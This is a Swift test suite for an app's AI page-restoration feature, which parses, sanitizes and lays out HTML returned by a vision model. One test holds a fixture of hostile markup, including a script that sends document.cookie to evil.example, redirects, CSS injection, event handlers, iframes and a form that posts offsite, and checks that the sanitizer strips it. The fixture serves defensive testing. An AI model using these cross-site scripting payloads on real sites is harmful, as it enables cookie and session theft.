import CoreGraphics
import Foundation
import ImageIO
import ScanKit
import Testing

/// Publication-style mock reply: TOC leaders, table, quote, footnote, header, page number and a crop.
let richHTMLReply = """
Here is the page:
```html
<style>
.page{padding:36px 40px 30px}
.run{display:flex;justify-content:space-between;font-size:8px;color:#666;border-bottom:0.5px solid #999}
h1{font-size:20px;text-align:center;margin:18px 0 4px;font-family:"Songti SC",serif}
.sub{text-align:center;font-size:11px;font-family:"PingFang SC",sans-serif}
.toc{display:flex;margin:2px 0}.toc .dots{flex:1;border-bottom:1px dotted #444;margin:0 4px 3px}
p.body{text-indent:2em;text-align:justify}
table{width:100%;font-size:9px}td,th{border:0.5px solid #333;padding:2px 4px}
blockquote{margin:6px 18px;font-style:italic}
.fn{font-size:7.5px;border-top:0.5px solid #999}
</style>
<article class="page">
  <header class="run"><span>观测笔记 · 冬季</span><span>3</span></header>
  <h1>河岸观测手记</h1>
  <p class="sub">记录人 林舟</p>
  <p class="toc"><span>第一章 晨间记录</span><span class="dots"></span><span>1</span></p>
  <p class="toc"><span>第二章 北岸巡查</span><span class="dots"></span><span>12</span></p>
  <p class="body">晨雾散去，水位回落。沿栈道向东记录三处观测点。</p>
  <blockquote>“河面平静时，可以看清芦苇倒影。”</blockquote>
  <table><thead><tr><th>点位</th><th>水位</th><th>备注</th></tr></thead>
  <tbody><tr><td>东栈道</td><td>1.2 米</td><td>可通行</td></tr><tr><td colspan="2">旧码头</td><td>观察</td></tr></tbody></table>
  <figure><img data-crop="0.1,0.6583,0.3333,0.1333" alt="河岸照片"><figcaption>图 1 河岸</figcaption></figure>
  <p class="fn">① 水位以 08:00 读数为准。</p>
  <footer style="text-align:center;font-size:8px">— 3 —</footer>
</article>
```
"""

@Suite("AI 整页 HTML 还原")
struct AIHTMLPageTests {
    @Test("出版级样张：目录点线、表格、引文、插图裁切与页码全部保留并编号可校对")
    func richSample() throws {
        let page = try AIHTMLPage.parse(richHTMLReply)
        #expect(page.html.hasPrefix("<article class=\"page\">"))
        #expect(page.css.contains(".toc .dots{flex:1;border-bottom:1px dotted #444;margin:0 4px 3px}"))
        #expect(page.css.contains("h1{font-size:20px;text-align:center;margin:18px 0 4px;font-family:var(--ss-serif)}"))
        #expect(page.css.contains("font-family:var(--ss-sans)"))
        #expect(page.crops == [CropRegion(x: 0.1, y: 0.6583, width: 0.3333, height: 0.1333)!])
        for text in ["河岸观测手记", "第一章 晨间记录\n1", "点位\t水位\t备注", "旧码头\t观察", "图 1 河岸", "— 3 —"] {
            #expect(page.plainText.contains(text.replacingOccurrences(of: "\n1", with: "1")) || page.plainText.contains(text), "\(text)")
        }
        let segments = page.segments
        #expect(segments.count >= 14)
        #expect(segments.first { $0.tag == "h1" }?.text == "河岸观测手记")
        #expect(segments.contains { $0.tag == "td" && $0.text == "1.2 米" })
        #expect(page.html.contains("colspan=\"2\""))
        #expect(!page.html.contains("Here is the page"))
        #expect(try page.validated() == page)
    }

    @Test("恶意脚本、事件、外链、嵌入、表单与 CSS 注入全部剥离，正文保留")
    func sanitizesHostileMarkup() throws {
        let hostile = """
        <!DOCTYPE html><html><head><meta http-equiv="refresh" content="0;url=https://evil.example/">
        <base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/a.css">
        <title>t</title><script>fetch('https://evil.example/'+document.cookie)</script>
        <style>@import url("https://evil.example/x.css");
        @font-face{font-family:x;src:url(https://evil.example/f.woff)}
        .page{background:url(https://evil.example/bg.png);color:#111;width:expression(alert(1))}
        p{behavior:url(x.htc);-moz-binding:url(x.xml#y);color:red}
        .esc{background:\\75 rl(https://evil.example)}
        a[href^="javascript:"]{color:blue}
        </style></head>
        <body onload="alert(1)"><article class="page" onclick="steal()">
        <SCRIPT SRC=https://evil.example/x.js></SCRIPT>
        <scr<script>ipt>alert(2)</script>
        <p style="color:#222;background-image:url('https://evil.example/p.png')" onmouseover="x()">安全正文</p>
        <a href="javascript:alert(3)">链接文字</a>
        <iframe src="https://evil.example/frame"></iframe><object data="https://evil.example/o.swf"></object>
        <embed src="https://evil.example/e.swf"><svg onload="alert(4)"><script>alert(5)</script><text>svg</text></svg>
        <form action="https://evil.example/post"><input name="q"><button>发送</button></form>
        <img src="https://evil.example/track.png" onerror="alert(6)">
        <img data-crop="0.1,0.1,0.2,0.2" src="https://evil.example/swap.png" onload="alert(7)" alt="插图">
        <img data-crop="javascript:alert(8)">
        <video src="https://evil.example/v.mp4"></video><audio src="x"></audio>
        <math><mi>x</mi></math><template><p>隐藏</p></template><noscript><p>noscript</p></noscript>
        <div style="position:fixed;color:#333" class="ok ss-page bad\"onx">尾注</div>
        </article></body></html>
        """
        let page = try AIHTMLPage.parse(hostile)
        let combined = (page.html + "\n" + page.css).lowercased()
        for forbidden in ["<script", "script>", "javascript", "onload", "onclick", "onerror", "onmouseover", "http",
                          "<iframe", "<object", "<embed", "<svg", "<form", "<input", "<button", "<video", "<audio",
                          "<link", "<meta", "<base", "<title", "<math", "<template", "<noscript", "url(", "@import",
                          "@font-face", "expression", "behavior", "binding", "src=", "href", "ss-page", "\\"] {
            #expect(!combined.contains(forbidden), "残留 \(forbidden)")
        }
        #expect(page.plainText.contains("安全正文"))
        #expect(page.plainText.contains("链接文字"))
        #expect(page.plainText.contains("尾注"))
        for leaked in ["alert(1)", "alert(5)", "document.cookie", "steal", "svg", "发送"] {
            #expect(!page.plainText.contains(leaked), "\(leaked)")
        }
        #expect(!page.plainText.contains("隐藏"))
        #expect(page.crops.count == 1)
        #expect(page.html.contains("<img alt=\"插图\" data-crop=\"0.1000,0.1000,0.2000,0.2000\">") ||
                page.html.contains("<img data-crop=\"0.1000,0.1000,0.2000,0.2000\" alt=\"插图\">"))
        #expect(page.css.contains("color:#111"))
        #expect(page.css.contains("p{color:red}"))
        #expect(page.html.contains("style=\"color:#222\""))
        #expect(page.html.contains("position:fixed;color:#333"))

        let document = page.document(canvas: CGSize(width: 405, height: 524.4), appearance: .init(paper: .warm),
                                     imageData: [page.crops[0]: "data:image/jpeg;base64,AAAA"])
        #expect(document.contains(AIHTMLPage.contentSecurityPolicy))
        #expect(document.contains("src=\"data:image/jpeg;base64,AAAA\""))
        #expect(!document.lowercased().contains("<script"))
        #expect(!document.contains("https://"))
    }

    @Test("模型文字里的尖括号保持为文本，实体正确解码")
    func entities() throws {
        let page = try AIHTMLPage.parse("<article><p>a &lt;b&gt; c &amp;amp; &#x4E2D;&#25991; &hellip; &bogus; 5 < 6</p></article>")
        #expect(page.plainText == "a <b> c &amp; 中文 … &bogus; 5 < 6")
        #expect(page.html.contains("a &lt;b&gt; c &amp;amp; 中文 … &amp;bogus; 5 &lt; 6"))
    }

    @Test("空白页、只有脚本的回复与超大回复判为无效页，可重试")
    func invalidReplies() {
        for reply in ["", "抱歉，我无法处理。", "<script>alert(1)</script>", "<article><img src=\"x.png\"></article>",
                      String(repeating: "<p>x</p>", count: 200_000)] {
            #expect(throws: AIRestoreError.self) { try AIHTMLPage.parse(reply) }
        }
    }

    @Test("段落校对写回 HTML 节点，未改段落保留内联样式，未知段落拒绝")
    func proofreadSegments() throws {
        let page = try AIHTMLPage.parse("<article><h1>旧<b>标题</b></h1><p>第一段<em>强调</em>。</p><p>第二<br>段</p></article>")
        let segments = page.segments
        #expect(segments.map(\.text) == ["旧标题", "第一段强调。", "第二\n段"])
        let edited = try page.replacing([segments[0].id: "新标题：更长的修订版", segments[2].id: "第二段\n换行"])
        #expect(edited.segments.map(\.text) == ["新标题：更长的修订版", "第一段强调。", "第二段\n换行"])
        #expect(edited.html.contains("<em>强调</em>"))
        #expect(edited.html.contains("第二段<br>换行"))
        #expect(edited.plainText.contains("新标题：更长的修订版"))
        #expect(!edited.plainText.contains("旧标题"))
        #expect(try page.replacing([:]) == page)
        #expect(throws: AIRestoreError.self) { try page.replacing([999: "x"]) }
        let hostile = try page.replacing([segments[1].id: "<script>alert(1)</script>"])
        #expect(!hostile.html.contains("<script"))
        #expect(hostile.html.contains("&lt;script&gt;"))
    }

    @Test("完整文档与围栏回复都只保留正文和样式")
    func documentForms() throws {
        let whole = try AIHTMLPage.parse("<!DOCTYPE html><html><head><style>p{color:#111}</style></head><body><p>正文</p></body></html>")
        #expect(whole.html == "<p data-ss=\"1\">正文</p>")
        #expect(whole.css == "p{color:#111}")
        let sloppy = try AIHTMLPage.parse("<ul><li>一<li>二</ul><table><tr><td>甲<td>乙<tr><td>丙<td>丁</table><p>未闭合")
        #expect(sloppy.plainText == "一\n二\n甲\t乙\n丙\t丁\n未闭合", "\(sloppy.html) \(sloppy.plainText)")
    }

    @Test("文档外壳固定页尺寸、纸色与内嵌字体，无衬线切换 PingFang")
    func shell() throws {
        let page = try AIHTMLPage.parse("<article class=\"page\"><p>正文</p></article>")
        let canvas = CGSize(width: 393.3, height: 524.4)
        let warm = page.document(canvas: canvas, appearance: .init(paper: .warm))
        #expect(warm.contains("width:393.30px!important;height:524.40px!important"))
        #expect(warm.contains("--ss-paper:#FBF8F1"))
        #expect(warm.contains("url(\"fonts/ScanSewNotoSerifSC-Regular.ttf\")"))
        #expect(warm.contains("--ss-serif:\"SS Serif\""))
        let white = page.document(canvas: canvas, appearance: .init(paper: .white))
        #expect(white.contains("--ss-paper:#FFFFFF"))
        let modern = page.document(canvas: canvas, appearance: .init(paper: .modern))
        #expect(modern.contains("--ss-serif:\"PingFang SC\""))
        let fit = AIHTMLPage.fitScript(canvas: canvas)
        #expect(fit.contains("const W = 393.30, H = 524.40"))
        #expect(fit.contains("document.fonts.ready"))
    }

    @Test("插图从高清原图无损裁切为 JPEG data URL，字体可导出为 TTF")
    func cropsAndFonts() async throws {
        let root = URL.temporaryDirectory.appending(path: UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: root) }
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
        let url = root.appending(path: "scan.png")
        let context = try #require(CGContext(data: nil, width: 1000, height: 1400, bitsPerComponent: 8, bytesPerRow: 0,
                                             space: CGColorSpaceCreateDeviceRGB(),
                                             bitmapInfo: CGImageAlphaInfo.noneSkipLast.rawValue))
        context.setFillColor(red: 1, green: 1, blue: 1, alpha: 1)
        context.fill(CGRect(x: 0, y: 0, width: 1000, height: 1400))
        context.setFillColor(red: 0.1, green: 0.4, blue: 0.8, alpha: 1)
        // Top-left crop (0.1, 0.1, 0.3, 0.2) == CG rect y from bottom 1400 - 140 - 280.
        context.fill(CGRect(x: 100, y: 1400 - 140 - 280, width: 300, height: 280))
        let image = try #require(context.makeImage())
        let destination = try #require(CGImageDestinationCreateWithURL(url as CFURL, "public.png" as CFString, 1, nil))
        CGImageDestinationAddImage(destination, image, nil)
        #expect(CGImageDestinationFinalize(destination))

        let crop = try #require(CropRegion(x: 0.1, y: 0.1, width: 0.3, height: 0.2))
        let images = try await AIHTMLPage.cropImages([crop], from: url)
        let dataURL = try #require(images[crop])
        #expect(dataURL.hasPrefix("data:image/jpeg;base64,"))
        let bytes = try #require(Data(base64Encoded: String(dataURL.dropFirst("data:image/jpeg;base64,".count))))
        let source = try #require(CGImageSourceCreateWithData(bytes as CFData, nil))
        let piece = try #require(CGImageSourceCreateImageAtIndex(source, 0, nil))
        #expect(piece.width == 300 && piece.height == 280)
        let pixel = try #require(CGContext(data: nil, width: 1, height: 1, bitsPerComponent: 8, bytesPerRow: 4,
                                           space: CGColorSpaceCreateDeviceRGB(), bitmapInfo: CGImageAlphaInfo.noneSkipLast.rawValue))
        pixel.draw(piece, in: CGRect(x: 0, y: 0, width: 1, height: 1))
        let rgb = try #require(pixel.data).assumingMemoryBound(to: UInt8.self)
        #expect(rgb[2] > 150 && rgb[0] < 60, "裁出的应是蓝色插图")
        let size = try AIHTMLPage.canvas(for: url)
        #expect(abs(size.height - 524.4) < 0.01 && abs(size.width - 374.57) < 0.01)

        try ReplicaTypeface.installFontFiles(in: root.appending(path: "fonts"))
        for weight in ["Regular", "SemiBold"] {
            let font = root.appending(path: "fonts/ScanSewNotoSerifSC-\(weight).ttf")
            let data = try Data(contentsOf: font)
            #expect(data.count > 5_000_000)
            #expect(CGFont(CGDataProvider(data: data as CFData)!) != nil)
        }
        try ReplicaTypeface.installFontFiles(in: root.appending(path: "fonts"))
    }

    @Test("整页 HTML 请求：带 OCR 参考与画布尺寸，满版封面跳过请求，max_tokens 16384")
    func pipeline() async throws {
        let root = URL.temporaryDirectory.appending(path: UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: root) }
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
        let url = root.appending(path: "page.png")
        func write(red: CGFloat, green: CGFloat, blue: CGFloat) throws {
            let context = try #require(CGContext(data: nil, width: 1200, height: 1600, bitsPerComponent: 8, bytesPerRow: 0,
                                                 space: CGColorSpaceCreateDeviceRGB(),
                                                 bitmapInfo: CGImageAlphaInfo.noneSkipLast.rawValue))
            context.setFillColor(red: red, green: green, blue: blue, alpha: 1)
            context.fill(CGRect(x: 0, y: 0, width: 1200, height: 1600))
            let destination = try #require(CGImageDestinationCreateWithURL(url as CFURL, "public.png" as CFString, 1, nil))
            CGImageDestinationAddImage(destination, try #require(context.makeImage()), nil)
            #expect(CGImageDestinationFinalize(destination))
        }
        let ocr = RecognizedText(lines: [
            .init(text: "河岸观测手祀", boundingBox: CGRect(x: 0.1, y: 0.8, width: 0.6, height: 0.04), confidence: 1)
        ], isCanonicalBookOCR: true)
        let configuration = URLSessionConfiguration.ephemeral
        configuration.protocolClasses = [HTMLFixtureProtocol.self]
        let client = VisionAPIClient(configuration: configuration)
        let provider = VisionProvider(name: "fixture", group: .custom, baseURL: "https://fixture.invalid/html/v1")
        try write(red: 1, green: 1, blue: 1)
        let restored = try await AIRestorePipeline.restoreHTML(url: url, savedOCR: ocr, client: client, provider: provider,
                                                               modelID: "vision-model", key: "fixture-key")
        let html = try #require(restored.html)
        #expect(html.plainText.contains("河岸观测手记"))
        #expect(restored.plainText == html.plainText)
        #expect(!restored.isArtwork)

        var trap = provider
        trap.baseURL = "https://fixture.invalid/401"
        try write(red: 0.8, green: 0.05, blue: 0.2)
        let cover = try await AIRestorePipeline.restoreHTML(url: url, savedOCR: ocr, client: client, provider: trap,
                                                            modelID: "vision-model", key: "fixture-key")
        #expect(cover.isArtwork && cover.html == nil && cover.plainText == nil)
        try write(red: 1, green: 1, blue: 1)
        let blank = try await AIRestorePipeline.restoreHTML(url: url, savedOCR: RecognizedText(lines: []), client: client,
                                                            provider: trap, modelID: "vision-model", key: "fixture-key")
        #expect(blank.isArtwork)
        #expect(VisionAPIClient.maxOutputTokens == 16_384)
    }

    @Test("旧缓存 JSON 无 html 字段仍可解码，新字段往返")
    func codableCompatibility() throws {
        let legacy = #"{"blocks":[{"type":"paragraph","text":"旧稿"}]}"#
        let decoded = try JSONDecoder().decode(AIRestoredPage.self, from: Data(legacy.utf8))
        #expect(decoded.html == nil && !decoded.isArtwork)
        let page = AIRestoredPage(html: try AIHTMLPage.parse("<p>正文</p>"))
        let roundTrip = try JSONDecoder().decode(AIRestoredPage.self, from: JSONEncoder().encode(page))
        #expect(roundTrip == page)
    }
}

private final class HTMLFixtureProtocol: URLProtocol, @unchecked Sendable {
    override class func canInit(with request: URLRequest) -> Bool { true }
    override class func canonicalRequest(for request: URLRequest) -> URLRequest { request }

    override func startLoading() {
        do {
            guard let url = request.url, let client, url.path == "/html/v1/chat/completions" else { throw URLError(.badURL) }
            let data = request.httpBody ?? readStream()
            guard let data, let body = try JSONSerialization.jsonObject(with: data) as? [String: Any],
                  body["max_tokens"] as? Int == 16_384,
                  let messages = body["messages"] as? [[String: Any]],
                  messages.first?["content"] as? String == AIHTMLPage.instruction,
                  let content = messages.last?["content"] as? [[String: Any]],
                  let prompt = content.last?["text"] as? String,
                  prompt.contains("河岸观测手祀"), prompt.contains("Page canvas: 393px wide × 524px tall"),
                  let image = (content.first?["image_url"] as? [String: String])?["url"],
                  image.hasPrefix("data:image/jpeg;base64,") else { throw URLError(.cannotParseResponse) }
            let payload: [String: Any] = ["choices": [["finish_reason": "stop", "message": [
                "reasoning_content": "<p>思考不应进入页面</p>", "content": richHTMLReply
            ]]]]
            let response = HTTPURLResponse(url: url, statusCode: 200, httpVersion: "HTTP/1.1", headerFields: nil)!
            client.urlProtocol(self, didReceive: response, cacheStoragePolicy: .notAllowed)
            client.urlProtocol(self, didLoad: try JSONSerialization.data(withJSONObject: payload))
            client.urlProtocolDidFinishLoading(self)
        } catch {
            client?.urlProtocol(self, didFailWithError: error)
        }
    }

    override func stopLoading() {}

    private func readStream() -> Data? {
        guard let stream = request.httpBodyStream else { return nil }
        stream.open()
        defer { stream.close() }
        var data = Data()
        var buffer = [UInt8](repeating: 0, count: 4096)
        while true {
            let count = stream.read(&buffer, maxLength: buffer.count)
            guard count > 0 else { return count == 0 ? data : nil }
            data.append(contentsOf: buffer.prefix(count))
        }
    }
}
